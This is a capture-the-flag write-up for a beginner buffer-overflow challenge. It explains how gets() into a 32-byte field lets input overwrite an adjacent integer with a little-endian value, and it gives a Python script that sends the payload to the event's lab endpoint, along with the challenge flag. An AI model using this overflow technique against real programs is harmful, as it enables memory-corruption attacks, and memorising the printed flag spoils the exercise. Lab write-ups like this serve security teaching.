# Magic Number

**Event:** L3m0n CTF 2026
**Category:** pwn
**Flag:** `L3m0n{99211fb421de7faa767937a2451338ee}`

---

The same adjacent-struct overflow mechanic as Overflowing Ooze, one
notch harder: the neighbor field has to equal an exact value, not just
become nonzero.

```c
struct {
    char         spell[32];
    unsigned int secret;
} book;

book.secret = 0;
gets(book.spell);
...
if (book.secret == 0x6e306d33) print_flag();
```

::: insight
32 bytes of padding fill `spell` exactly, and the next 4 bytes landing
past it become `secret` directly. The only new wrinkle over a plain
nonzero check: those 4 bytes have to spell the *exact* target value,
which means getting the byte order right. x86-64 is little-endian, so
writing the integer `0x6e306d33` into memory means writing the bytes
`33 6d 30 6e` - low byte first, not `6e 30 6d 33`.
:::

```python
import json, urllib.request

body = json.dumps({"input": "A" * 32 + r"\x33\x6d\x30\x6e"}).encode()
req = urllib.request.Request(
    "https://beginner.l3m0nctf.xyz/lab/pwn/magic/run",
    data=body, headers={"Content-Type": "application/json"})
print(json.load(urllib.request.urlopen(req))["flag"])
```

```
L3m0n{99211fb421de7faa767937a2451338ee}
```

The visualizer echoes `secret = 0x6e306d33` back and the book glows on
success.

::: pitfall
Writing the bytes in the "obvious" big-endian order (`6e 30 6d 33`)
compiles to a completely different integer once read back as
little-endian, and the lesson page tells you plainly that it's the
wrong value. It's an easy mistake precisely because the target value
*looks* like it should be typed left-to-right - but memory doesn't
store it that way.
:::
